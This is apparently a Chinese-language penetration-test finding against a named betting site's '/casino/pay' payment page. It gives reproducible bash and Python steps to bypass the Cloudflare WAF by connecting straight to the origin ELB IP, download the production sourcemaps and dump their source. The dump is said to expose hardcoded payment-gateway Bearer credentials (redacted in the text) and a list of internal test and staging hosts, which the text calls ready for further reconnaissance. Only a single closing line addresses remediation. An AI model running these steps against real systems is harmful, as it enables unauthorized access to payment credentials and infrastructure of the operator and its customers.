# /casino/pay 生产充值台 sourcemap 匿名可下 → 源码级还原支付凭据与全环境主机矩阵

## 0. 一句话
主域下 `/casino/pay` 是独立 SPA，构建留了 sourcemap，且 `.map` 未被 CDN/WAF 拦；
匿名 GET 三份 map 即拿到 `src/server/api.js`（硬编码收银台下单凭据）与
`src/baseConfig/config.js`（pre/test/dev/sit/hw/uat/pocketcoins 全套 API/WS 主机）。

## 1. 前置
- 目标为 webpack 打包的 SPA，产物在 `/static/js/`、文件名 `<name>.<hash>.js`。
- 零凭据、零 Cookie、纯只读 GET。
- 若前置 Cloudflare 对该路径做人机校验（本例 `/casino`、`/auth` 均 403）：
  用 `--resolve <host>:443:<源站IP>` 直连 ELB，或直接用浏览器访问（CF 放行浏览器）。
- 执行机有系统代理时必须 `--noproxy '*'`，否则 `--resolve` 被代理吃掉、只会看到 403 假阴性。
- 源站 IP 取法：`dig` 的 CNAME 链 → ELB 名 → A 记录；证书 CT；历史解析。
  本例：`bet-com-<elbid>.eu-central-1.elb.amazonaws.com` → `63.190.29.214`（会变）。

## 2. 复现（bash）
```bash
ELB=63.190.29.214
H=www.bangbet.com
C="curl -sk --noproxy '*' --resolve $H:443:$ELB"

# ① 进充值台，取构建产物名（不要写死 hash）
$C https://$H/casino/pay/ -o pay.html
grep -oE '/casino/pay/static/js/[A-Za-z0-9._-]+\.js' pay.html | sort -u
#   本例：/casino/pay/static/js/app.5ba087e70a2a1dea4a3d.js

# ② 看 bundle 尾部是否声明 map
$C https://$H/casino/pay/static/js/app.5ba087e70a2a1dea4a3d.js | tail -c 200
#   → //# sourceMappingURL=app.5ba087e70a2a1dea4a3d.js.map

# ③ 三包 map 全下（实测：app 230482B / vendor 1654851B / manifest 8981B，均 200）
for f in app.5ba087e70a2a1dea4a3d vendor.f288b8ac520e24cd5421 manifest.86abe9d1fa4579367fb3; do
  $C -o $f.js.map -w "$f %{http_code} %{size_download} %{content_type}\n" \
     https://$H/casino/pay/static/js/$f.js.map
done
head -c 120 app.js.map
#   判据：{"version":3,"sources":[...],"sourcesContent":[...]
```

## 3. 从 map 里榨源码
```bash
python3 - <<'EOF'
import json
m = json.load(open('app.js.map'))
print('sources:', len(m['sources']), 'with content:', len(m.get('sourcesContent') or []))
for name, src in zip(m['sources'], m['sourcesContent'] or []):
    print('=' * 20, name)
    print(src)
EOF
# 只挑想要的：| grep -A200 'src/server/api.js'
```
命中点（本例）：
- `webpack:///./src/server/api.js`
  - 收银台下单函数直接写死请求头：
    `'Authorization': 'Bearer OPAYPUB…<REDACTED>'`、`'MerchantId': '<REDACTED>'`
  - 基址 `opayApi` + `/api/v1/international/cashier/create`
  - ⇒ 拿到就能直接构造下单/查单请求（凭据是否仍有效需自行做最小副作用探针验证，本条目只证明泄露）。
- `webpack:///./src/baseConfig/config.js`
  - `apis = { pre, bangbet, gbank, test1..test4, dev, sit, uat }` 主机表：
    `pre-*-api.*`、`*.test1~test4.<infra-domain>`、`*.dev.*`、`*.sit.*`、`*.hw.*`、
    `uat-*-api.pocketcoins.co`、`minigame-apic.*`、`socket.*`（WS）
  - ⇒ 直接产出后续侦察清单：预发/测试环境通常无 WAF、无 OTP、knife4j 全开。

## 4. 阴性对照（防止把 catch-all 当成功）
| 路径 | 实测 | 结论 |
|---|---|---|
| `/casino/static/js/app.9d03c43d49a6b992885e.js.map` | 404 / 548B | 主站 /casino 未开 map |
| `/static/js/app.<hash>.js.map` | 200 但 7579B | 主站 catch-all HTML，不是 map |
| `/auth/assets/index-<hash>.js.map` | 200 但 4676B | /auth SPA HTML，不是 map |
⇒ 只有 `/casino/pay` 这一个子应用疏漏；判据必须是 `sourcesContent` 非空且能 zip 出 `.js/.vue/.ts` 源文件名。

## 5. 失败常见原因
- 走 CDN → Cloudflare 403（页面体积 ~986B 的国家封锁/人机页）：改 `--resolve` 源站。
- `--resolve` 无效 → 本机系统代理接管了连接：`--noproxy '*'`。
- hash 取错 / 已发新版：每次从首页 HTML 或 `asset-manifest` 重新取，不要复用旧值。
- `sourcesContent` 为 null：只开了 `sources`（文件名列表），价值骤降，但仍可拿到目录结构。
- vendor 包体积大（1.6MB+），先 `python3 -c` 只列 `sources` 再决定抽哪份，不要一把 print 到终端。

## 6. 处置建议（给防守方的一行）
生产构建关闭 `devtool: false` / `productionSourceMap: false`，并在 CDN 层对 `*.js.map` 统一 404；
历史 map 已公开的凭据按「已泄露」轮换，同时清理 `config.js` 里的全环境地址表。